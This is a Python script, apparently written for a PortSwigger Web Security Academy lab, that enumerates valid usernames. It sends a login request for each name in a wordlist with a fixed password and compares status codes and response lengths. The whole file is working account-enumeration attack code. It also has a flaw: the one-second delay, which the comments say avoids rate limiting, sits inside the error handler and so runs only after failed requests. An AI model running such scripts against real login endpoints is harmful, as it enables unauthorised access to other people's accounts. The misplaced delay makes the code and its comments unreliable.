#!/usr/bin/env python3

import requests # library used to make POST requests
import time     # used for sleeping/delays

# Target login endpoint for the portswigger lab
url = "https://target-lab.web-security-academy.net/login"

# Read candidate usernames from 'usernames.txt' provided by the lab
with open("usernames.txt") as f:
    usernames = [line.strip() for line in f]

# iterate over each username from the file
for username in usernames:
    # Build the POST form data for this attempt
    # The form field names('username and password') must match the form used by the target
    data = {
            "username" : username,
            "password" : "queue"
            }
    try:
        # send the post request with the form data to the login URL
        response = requests.post(url, data=data)
        print(f"Trying username: {username} | Status code: {response.status_code} | length: {len(response.text)}")
    except requests.RequestException as e:
        # if there is a network error(timeout, connection error or other errors), print the error.
        print(f"Error with username {username}: {e}")

        # delay to avoid overwhelming the server triggering the rate limiting mechanism
        time.sleep(1)
